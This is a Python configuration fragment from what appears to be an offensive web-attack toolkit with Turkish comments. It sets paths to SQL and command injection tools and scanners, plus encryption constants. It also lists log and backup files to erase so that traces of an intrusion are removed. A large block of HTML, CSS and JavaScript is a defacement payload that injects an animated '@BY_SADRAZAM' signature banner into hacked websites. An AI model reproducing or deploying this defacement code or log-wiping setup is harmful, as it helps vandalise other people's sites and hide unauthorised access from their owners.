COMMIX        = os.path.join(os.path.expanduser("~"), "commix", "commix.py")
NOSQLMAP      = os.path.join(os.path.expanduser("~"), "NoSQLMap", "nosqlmap.py")
BBQSQL        = os.path.join(os.path.expanduser("~"), "bbqsql", "bbqsql.py")
JSQL          = os.path.join(os.path.expanduser("~"), "jsql", "jsql.jar")
MOLE          = os.path.join(os.path.expanduser("~"), "themole", "mole.py")
NUCLEI        = "nuclei"
# V2.100.0: Windows'ta ZAP "zap.bat"/"zap.exe" olarak kurulur
ZAP           = "zap.bat" if os.name == "nt" else "zap.sh"
NIKTO         = "nikto"
WPSCAN        = "wpscan"
WAPITI        = "wapiti"
BURP          = "burpsuite"


# ═══════════════════════════════════════════════════════════════════
# V88 — ŞİFRELEME + DOĞRULAMA + GÜVENLİK KODU + ENJEKSİYON
# ═══════════════════════════════════════════════════════════════════

# AES-256-GCM şifreleme (en sert simetrik şifreleme)
SIFRELEME_ALGORITMA = "AES-256-GCM"
SIFRELEME_IV_BOYUT  = 12   # GCM için 12 byte IV
SIFRELEME_AYIK_BOYUT = 16  # GCM auth tag

# PBKDF2 anahtar türetme
PBKDF2_TUR         = 600000  # OWASP 2023 önerisi
PBKDF2_TUZ_BOYUT   = 16

# V122: Veri doğrulama ağırlıkları (config'te, test edilebilir)
# BUG-M4 FIX: Toplam 1.25 → 1.0 düzeltildi (git 0.3→0.15, domain 0.4→0.35)
DOGRULAMA_AGIRLIKLAR = {
    "domain":    0.35,
    "email":     0.20,
    "url":       0.15,
    "config":    0.10,
    "git":       0.15,
    "framework": 0.03,
    "ip":        0.02,
}
# Toplam: 0.35+0.20+0.15+0.10+0.15+0.03+0.02 = 1.00

# Veri doğrulama eşiği (0-1.0)
# V203-FIX-6 ile uyumlu: veri doğrulama eşiği de 0.3→0.45
DOGRULAMA_ESIGI     = 0.45

# Güvenlik kodu dosyası
GUVENLIK_KODU_DOSYA = ".sveyat_guvenc"

# İz silme
IZ_SILME_LOG_DOSYALARI = [".access_log", ".error_log", "access.log", "error.log"]
IZ_SILME_TEMP_DOSYALAR = [".swp", ".swo", "~", ".bak", ".old"]

# V88: Kaynak kod enjeksiyonu (siteye @BY_SADRAZAM dalgalı HTML)
ENJEKSIYON_MARKER = "<!-- SQL_VEYAT_V88_ENJEKSIYON -->"
ENJEKSIYON_HTML = """
<style>
@keyframes sveyat_dalga {
  0%, 100% { transform: translateY(0) rotate(0deg); }
  25% { transform: translateY(-15px) rotate(2deg); }
  50% { transform: translateY(0) rotate(0deg); }
  75% { transform: translateY(15px) rotate(-2deg); }
}
@keyframes sveyat_parla {
  0%, 100% { text-shadow: 0 0 10px #ff0044, 0 0 20px #ff0044; opacity: 1; }
  50% { text-shadow: 0 0 30px #00ff88, 0 0 50px #00ff88; opacity: 0.7; }
}
.sveyat-mark {
  position: fixed;
  top: 20px;
  right: 20px;
  z-index: 999999;
  font-family: 'Courier New', monospace;
  font-size: 28px;
  font-weight: bold;
  color: #ff0044;
  animation: sveyat_dalga 2s ease-in-out infinite, sveyat_parla 3s ease-in-out infinite;
  pointer-events: none;
  user-select: none;
  text-transform: uppercase;
  letter-spacing: 3px;
}
.sveyat-mark span {
  display: inline-block;
  animation: sveyat_dalga 2s ease-in-out infinite;
}
.sveyat-mark span:nth-child(odd) { animation-delay: 0.1s; }
.sveyat-mark span:nth-child(even) { animation-delay: 0.2s; }
</style>
<div class="sveyat-mark" id="sveyat-mark">
""" + "".join(f"<span>{c}</span>" for c in "@BY_SADRAZAM") + """
</div>
<script>
// V88: @BY_SADRAZAM — dalgalı yazı, site kapanana kadar görünür
(function() {
  var mark = document.getElementById('sveyat-mark');
  if (!mark) return;
  // Her 500ms'de dalga animasyonunu yenile
  setInterval(function() {
    mark.style.animation = 'none';
    void mark.offsetHeight; // reflow trigger
    mark.style.animation = 'sveyat_dalga 2s ease-in-out infinite, sveyat_parla 3s ease-in-out infinite';
  }, 500);
})();
</script>
"""
